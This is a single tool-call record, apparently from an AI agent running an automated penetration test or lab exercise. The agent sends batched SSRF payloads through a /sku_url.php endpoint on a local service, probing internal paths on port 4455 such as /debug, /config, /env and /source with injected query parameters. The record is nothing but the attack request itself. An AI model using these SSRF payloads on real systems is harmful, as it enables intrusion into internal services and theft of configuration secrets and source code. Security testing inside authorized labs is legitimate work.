# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s返回，测试已发现端点的参数注入面+更多路径枚举","directly_call_identifier":"ssrf_4455_param_injection_enum","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":8,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","packet":"POST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nUser-Agent: Mozilla/5.0\nContent-Type: application/x-www-form-urlencoded\nAccept: */*\n\nurl={{PATH}}","paths":"http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation%3Fsku%3DTESTINJECT1\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fsku%3DTRF123\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer%3Fid%3D1\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdata%3Dtest\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fdebug\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fconfig\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fenv\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsource","redirect-times":0,"timeout":10}}
```

